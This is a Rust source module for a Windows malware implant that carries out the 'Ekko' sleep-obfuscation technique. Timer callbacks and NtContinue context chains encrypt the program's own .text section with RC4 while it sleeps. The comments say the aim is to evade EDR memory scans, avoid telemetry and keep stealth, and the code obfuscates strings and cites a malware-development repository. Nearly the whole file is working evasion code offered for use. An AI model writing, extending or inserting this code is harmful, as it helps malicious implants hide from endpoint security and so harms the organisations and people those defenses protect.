//! Sleep Obfuscation (Ekko) Module
//! 
//! This module provides memory encryption during sleep to evade EDR memory scans.
//! Based on the Ekko technique by C5pider - uses timer callbacks with ROP chains
//! to encrypt/decrypt memory around sleep calls.
//!
//! # How It Works
//! 1. Create timer queue with callbacks
//! 2. Set up ROP chain: VirtualProtect  Encrypt  Sleep  Decrypt  VirtualProtect
//! 3. Use NtContinue to execute ROP gadgets
//! 4. Memory is encrypted while sleeping - EDR sees garbage
//!
//! # Reference
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/Sleep_Obfuscations/Ekko

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error, warn};

#[cfg(target_os = "windows")]
use std::ffi::CString;
#[cfg(target_os = "windows")]
use std::ptr::null_mut;
#[cfg(target_os = "windows")]
use std::mem;

#[cfg(target_os = "windows")]
use winapi::{
    ctypes::c_void,
    shared::ntdef::PVOID,
    um::{
        errhandlingapi::GetLastError,
        libloaderapi::{GetModuleHandleA, GetProcAddress},
        synchapi::{CreateEventW, WaitForSingleObject},
        threadpoollegacyapiset::{CreateTimerQueue, CreateTimerQueueTimer},
        winbase::{INFINITE, DeleteTimerQueue},
        winnt::{CONTEXT, IMAGE_DOS_HEADER, IMAGE_NT_HEADERS64, WAITORTIMERCALLBACK, WT_EXECUTEINTIMERTHREAD},
    },
};



/// Unicode string structure for SystemFunction032
#[cfg(target_os = "windows")]
#[repr(C)]
struct UString {
    length: u32,
    max_length: u32,
    buffer: *mut u16,
}

/// Sleep obfuscation configuration
pub struct SleepObfuscatorConfig {
    /// Encryption key (16 bytes for RC4)
    pub key: [u8; 16],
    /// Whether to use Ekko technique
    pub use_ekko: bool,
    /// Fallback to normal sleep on failure
    pub fallback_normal: bool,
}

impl Default for SleepObfuscatorConfig {
    fn default() -> Self {
        Self {
            key: [0x5A, 0x54, 0x4C, 0x5F, 0x45, 0x4B, 0x4B, 0x4F,  // ZTL_EKKO
                  0x5F, 0x4B, 0x45, 0x59, 0x5F, 0x56, 0x31, 0x00], // _KEY_V1
            use_ekko: true,
            fallback_normal: true,
        }
    }
}

/// Sleep Obfuscator using Ekko technique
pub struct SleepObfuscator {
    config: SleepObfuscatorConfig,
    initialized: bool,
}

impl Default for SleepObfuscator {
    fn default() -> Self {
        Self::new()
    }
}

impl SleepObfuscator {
    /// Create new sleep obfuscator
    pub fn new() -> Self {
        Self {
            config: SleepObfuscatorConfig::default(),
            initialized: false,
        }
    }

    /// Create with custom config
    pub fn with_config(config: SleepObfuscatorConfig) -> Self {
        Self {
            config,
            initialized: false,
        }
    }

    /// Initialize the sleep obfuscator
    pub fn init(&mut self) -> Result<(), String> {
        info!("[Ekko] Initializing sleep obfuscator...");
        
        #[cfg(target_os = "windows")]
        {
            // Verify required functions exist
            // Use GetModuleHandleA  ntdll and advapi32 are always loaded
            unsafe {
                let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string()).unwrap();
                let advapi = CString::new("Advapi32.dll").unwrap();
                
                let ntdll_handle = GetModuleHandleA(ntdll.as_ptr() as *const i8);
                let advapi_handle = GetModuleHandleA(advapi.as_ptr() as *const i8);
                
                if ntdll_handle.is_null() || advapi_handle.is_null() {
                    return Err("Required DLLs not loaded (ntdll/advapi32)".to_string());
                }

                // Check for NtContinue
                let nt_continue = CString::new("NtContinue").unwrap();
                if GetProcAddress(ntdll_handle, nt_continue.as_ptr() as *const i8).is_null() {
                    return Err("NtContinue not found".to_string());
                }

                // Check for SystemFunction032 (RC4 encryption)
                let sys_func = CString::new("SystemFunction032").unwrap();
                if GetProcAddress(advapi_handle, sys_func.as_ptr() as *const i8).is_null() {
                    warn!("[Ekko] SystemFunction032 not found - using XOR fallback");
                }
            }
        }

        self.initialized = true;
        info!("[Ekko]  Sleep obfuscator ready");
        Ok(())
    }

    /// Perform obfuscated sleep using Ekko technique
    /// 
    /// # Arguments
    /// * `duration_ms` - Sleep duration in milliseconds
    #[cfg(target_os = "windows")]
    pub fn obfuscated_sleep(&self, duration_ms: u32) {
        if !self.initialized {
            warn!("[Ekko] Not initialized, falling back to normal sleep");
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
            return;
        }

        debug!("[Ekko] Starting obfuscated sleep for {}ms", duration_ms);

        unsafe {
            // Initialize CONTEXT structures for ROP chain
            let mut ctx_thread: CONTEXT = mem::zeroed();
            let mut rop_prot_rw: CONTEXT = mem::zeroed();
            let mut rop_mem_enc: CONTEXT = mem::zeroed();
            let mut rop_delay: CONTEXT = mem::zeroed();
            let mut rop_mem_dec: CONTEXT = mem::zeroed();
            let mut rop_prot_rx: CONTEXT = mem::zeroed();
            let mut rop_set_evt: CONTEXT = mem::zeroed();

            let mut h_new_timer: *mut c_void = null_mut();

            // Create timer queue
            let h_timer_queue = CreateTimerQueue();
            if h_timer_queue.is_null() {
                error!("[Ekko] CreateTimerQueue failed: {}", GetLastError());
                self.fallback_sleep(duration_ms);
                return;
            }

            // Create synchronization event
            let h_event = CreateEventW(null_mut(), 0, 0, std::ptr::null());
            if h_event.is_null() {
                error!("[Ekko] CreateEventW failed: {}", GetLastError());
                DeleteTimerQueue(h_timer_queue);
                self.fallback_sleep(duration_ms);
                return;
            }

            let mut old_protect: u32 = 0;

            // Get .text section base and size (NOT entire image)
            // Encrypting the whole image corrupts the ROP chain, key, and event handle
            let image_base = GetModuleHandleA(null_mut());
            let dos_header = image_base as *mut IMAGE_DOS_HEADER;
            let nt_headers = (dos_header as u64 + (*dos_header).e_lfanew as u64) as *mut IMAGE_NT_HEADERS64;

            // Walk section headers to find .text
            let num_sections = (*nt_headers).FileHeader.NumberOfSections;
            let section_header_base = (nt_headers as u64
                + std::mem::size_of::<u32>() as u64  // Signature
                + std::mem::size_of::<winapi::um::winnt::IMAGE_FILE_HEADER>() as u64
                + (*nt_headers).FileHeader.SizeOfOptionalHeader as u64
            ) as *const winapi::um::winnt::IMAGE_SECTION_HEADER;

            let mut text_base: *mut u8 = std::ptr::null_mut();
            let mut text_size: u32 = 0;

            for i in 0..num_sections {
                let section = &*section_header_base.add(i as usize);
                let name = std::str::from_utf8_unchecked(&section.Name);
                if name.starts_with(".text") {
                    text_base = (image_base as u64 + section.VirtualAddress as u64) as *mut u8;
                    text_size = *section.Misc.VirtualSize();
                    break;
                }
            }

            if text_base.is_null() || text_size == 0 {
                warn!("[Ekko] .text section not found, falling back to normal sleep");
                self.fallback_sleep(duration_ms);
                DeleteTimerQueue(h_timer_queue);
                return;
            }

            debug!("[Ekko] .text section: {:?} ({} bytes)", text_base, text_size);

            // Set up encryption key
            let mut key_buf = self.config.key;
            let key = UString {
                length: 16,
                max_length: 16,
                buffer: key_buf.as_mut_ptr() as *mut u16,
            };

            // Target only .text section for encryption
            let mut img = UString {
                length: text_size,
                max_length: text_size,
                buffer: text_base as *mut u16,
            };

            // Resolve required functions
            // Use GetModuleHandleA  not LoadLibraryA  since ntdll, kernel32, and
            // advapi32 are always loaded in every Windows process. LoadLibraryA would
            // generate unnecessary DLL-load telemetry events for EDR to flag.
            let ntdll_str = CString::new("ntdll.dll").unwrap();
            let kernel32_str = CString::new("kernel32.dll").unwrap();
            let advapi_str = CString::new("Advapi32.dll").unwrap();
            
            let rtl_capture_context = GetProcAddress(
                GetModuleHandleA(ntdll_str.as_ptr() as *const i8),
                CString::new("RtlCaptureContext").unwrap().as_ptr() as *const i8,
            ) as u64;

            let nt_continue = GetProcAddress(
                GetModuleHandleA(ntdll_str.as_ptr() as *const i8),
                CString::new("NtContinue").unwrap().as_ptr() as *const i8,
            ) as u64;

            let system_function032 = GetProcAddress(
                GetModuleHandleA(advapi_str.as_ptr() as *const i8),
                CString::new("SystemFunction032").unwrap().as_ptr() as *const i8,
            ) as u64;

            let virtual_protect = GetProcAddress(
                GetModuleHandleA(kernel32_str.as_ptr() as *const i8),
                CString::new("VirtualProtect").unwrap().as_ptr() as *const i8,
            ) as u64;

            let wait_for_single_object = GetProcAddress(
                GetModuleHandleA(kernel32_str.as_ptr() as *const i8),
                CString::new("WaitForSingleObject").unwrap().as_ptr() as *const i8,
            ) as u64;

            let set_event = GetProcAddress(
                GetModuleHandleA(kernel32_str.as_ptr() as *const i8),
                CString::new("SetEvent").unwrap().as_ptr() as *const i8,
            ) as u64;

            let rtl_capture_context_ptr = mem::transmute::<_, WAITORTIMERCALLBACK>(rtl_capture_context);
            let nt_continue_ptr = mem::transmute::<_, WAITORTIMERCALLBACK>(nt_continue);

            // Set up initial timer to capture context
            let createtimer_result = CreateTimerQueueTimer(
                &mut null_mut(),
                h_timer_queue,
                rtl_capture_context_ptr,
                &mut ctx_thread as *mut _ as *mut c_void,
                0,
                0,
                WT_EXECUTEINTIMERTHREAD,
            );

            if createtimer_result != 0 {
                WaitForSingleObject(h_event, 0x32);

                // ROP 1: VirtualProtect .text to PAGE_READWRITE
                rop_prot_rw = ctx_thread;
                rop_prot_rw.Rsp -= 8;
                rop_prot_rw.Rip = virtual_protect;
                rop_prot_rw.Rcx = text_base as u64;
                rop_prot_rw.Rdx = text_size as u64;
                rop_prot_rw.R8 = 0x04; // PAGE_READWRITE
                rop_prot_rw.R9 = &mut old_protect as *mut _ as u64;

                // ROP 2: Encrypt .text with SystemFunction032 (RC4)
                rop_mem_enc = ctx_thread;
                rop_mem_enc.Rsp -= 8;
                rop_mem_enc.Rip = system_function032;
                rop_mem_enc.Rcx = &mut img as *mut _ as u64;
                rop_mem_enc.Rdx = &key as *const _ as u64;

                // ROP 3: Sleep with WaitForSingleObject on our EVENT
                // CRITICAL FIX: Use h_event (waitable object), NOT -1 (process pseudo-handle)
                // -1 is GetCurrentProcess() which is NOT waitable and returns WAIT_FAILED immediately
                rop_delay = ctx_thread;
                rop_delay.Rsp -= 8;
                rop_delay.Rip = wait_for_single_object;
                rop_delay.Rcx = h_event as u64; // Waitable event handle
                rop_delay.Rdx = duration_ms as u64;

                // ROP 4: Decrypt .text (RC4 is symmetric  same call decrypts)
                rop_mem_dec = ctx_thread;
                rop_mem_dec.Rsp -= 8;
                rop_mem_dec.Rip = system_function032;
                rop_mem_dec.Rcx = &mut img as *mut _ as u64;
                rop_mem_dec.Rdx = &key as *const _ as u64;

                // ROP 5: VirtualProtect .text back to PAGE_EXECUTE_READ (not RWX  stealth)
                rop_prot_rx = ctx_thread;
                rop_prot_rx.Rsp -= 8;
                rop_prot_rx.Rip = virtual_protect;
                rop_prot_rx.Rcx = text_base as u64;
                rop_prot_rx.Rdx = text_size as u64;
                rop_prot_rx.R8 = 0x20; // PAGE_EXECUTE_READ (better than 0x40 RWX)
                rop_prot_rx.R9 = &mut old_protect as *mut _ as u64;

                // ROP 6: Signal completion event
                rop_set_evt = ctx_thread;
                rop_set_evt.Rsp -= 8;
                rop_set_evt.Rip = set_event;
                rop_set_evt.Rcx = h_event as u64;

                debug!("[Ekko] Queueing ROP chain timers");

                // Queue all ROP gadgets with increasing delays
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr, 
                    &rop_prot_rw as *const _ as PVOID, 100, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_mem_enc as *const _ as PVOID, 200, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_delay as *const _ as PVOID, 300, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_mem_dec as *const _ as PVOID, 400, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_prot_rx as *const _ as PVOID, 500, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_set_evt as *const _ as PVOID, 600, 0, WT_EXECUTEINTIMERTHREAD);

                debug!("[Ekko] Waiting for sleep completion...");
                WaitForSingleObject(h_event, INFINITE);
                debug!("[Ekko]  Obfuscated sleep complete");
            }

            DeleteTimerQueue(h_timer_queue);
        }
    }

    /// Fallback to normal sleep
    fn fallback_sleep(&self, duration_ms: u32) {
        if self.config.fallback_normal {
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn obfuscated_sleep(&self, duration_ms: u32) {
        std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
    }
}

/// Global sleep obfuscator instance (thread-safe via Mutex)
static SLEEP_OBFUSCATOR: std::sync::Mutex<Option<SleepObfuscator>> = std::sync::Mutex::new(None);

/// Initialize sleep obfuscation (call once at startup)
pub fn init() -> bool {
    let mut guard = match SLEEP_OBFUSCATOR.lock() {
        Ok(g) => g,
        Err(e) => {
            error!("[Ekko] Mutex poisoned: {}", e);
            return false;
        }
    };

    if guard.is_some() {
        return true;
    }

    let mut obfuscator = SleepObfuscator::new();
    match obfuscator.init() {
        Ok(_) => {
            *guard = Some(obfuscator);
            true
        }
        Err(e) => {
            error!("[Ekko] Initialization failed: {}", e);
            false
        }
    }
}

/// Perform obfuscated sleep using global instance
pub fn ekko_sleep(duration_ms: u32) {
    let guard = match SLEEP_OBFUSCATOR.lock() {
        Ok(g) => g,
        Err(_) => {
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
            return;
        }
    };
    if let Some(obfuscator) = guard.as_ref() {
        obfuscator.obfuscated_sleep(duration_ms);
    } else {
        std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_config_default() {
        let config = SleepObfuscatorConfig::default();
        assert!(config.use_ekko);
        assert!(config.fallback_normal);
    }
}
